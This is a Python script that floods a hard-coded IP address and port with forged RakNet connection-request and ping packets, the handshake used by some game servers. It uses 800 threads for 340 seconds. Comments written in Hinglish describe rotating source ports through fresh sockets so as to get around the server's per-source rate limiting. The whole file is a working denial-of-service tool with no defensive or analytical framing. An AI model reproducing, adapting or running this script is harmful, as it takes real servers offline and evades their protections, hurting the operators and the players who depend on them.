import socket, os, struct, random, time, threading

TARGET   = "34.0.15.248"
PORT     = 13162
DURATION = 340
THREADS  = 800

RAKNET_MAGIC = bytes([
    0x00, 0xff, 0xff, 0x00,
    0xfe, 0xfe, 0xfe, 0xfe,
    0xfd, 0xfd, 0xfd, 0xfd,
    0x12, 0x34, 0x56, 0x78
])

def build_req1():
    pkt  = b'\x05'
    pkt += RAKNET_MAGIC
    pkt += b'\x0b'
    pkt += b'\x00' * (1200 - len(pkt) - 4)
    return pkt

def build_ping():
    pkt  = b'\x01'
    pkt += struct.pack('>Q', int(time.time() * 1000) & 0xFFFFFFFFFFFFFFFF)
    pkt += RAKNET_MAGIC
    pkt += struct.pack('>Q', random.randint(0, 0xFFFFFFFFFFFFFFFF))
    return pkt

def build_req2():
    pkt  = b'\x07'
    pkt += RAKNET_MAGIC
    pkt += b'\x04'
    pkt += socket.inet_aton(TARGET)
    pkt += struct.pack('>H', PORT)
    pkt += struct.pack('>H', 1200)
    pkt += struct.pack('>Q', random.randint(0, 0xFFFFFFFFFFFFFFFF))
    return pkt

BUILDERS = [
    build_req1, build_req1, build_req1,  # heaviest
    build_req2, build_req2,
    build_ping,
]

# prebake
PKTS = []
for _ in range(10000):
    try:
        PKTS.append(random.choice(BUILDERS)())
    except:
        PKTS.append(build_ping())

sent = 0
lock = threading.Lock()
stop = threading.Event()

# source port rotation — har packet alag port se
# server dekhta hai alag source = rate limit bypass
def flood(tid):
    global sent
    n     = len(PKTS)
    idx   = (tid * 137) % n
    local = 0

    while not stop.is_set():
        # naya socket = naya ephemeral source port
        # server pe alag source dikhta hai
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
            sock.setblocking(False)

            # burst 500 packets ek socket se phir rotate
            burst = 0
            while not stop.is_set() and burst < 500:
                try:
                    sock.sendto(PKTS[idx % n], (TARGET, PORT))
                    local += 1
                    idx   += 1
                    burst += 1
                except BlockingIOError:
                    pass
                except:
                    break
            sock.close()
        except:
            pass

    with lock:
        sent += local

def stats():
    start = time.time()
    prev  = 0
    while not stop.is_set():
        time.sleep(10)
        cur     = sent
        elapsed = time.time() - start
        pps     = (cur - prev) / 10
        prev    = cur
        print(f"[*] {elapsed:.0f}s | {cur:,} | {pps:,.0f} pps", flush=True)

print(f"[*] source port rotating | {TARGET}:{PORT} | {THREADS} threads", flush=True)

threading.Thread(target=stats, daemon=True).start()

threads = []
for i in range(THREADS):
    t = threading.Thread(target=flood, args=(i,), daemon=True)
    t.start()
    threads.append(t)

time.sleep(DURATION)
stop.set()
for t in threads:
    t.join(timeout=2)

print(f"[*] done — {sent:,}", flush=True)
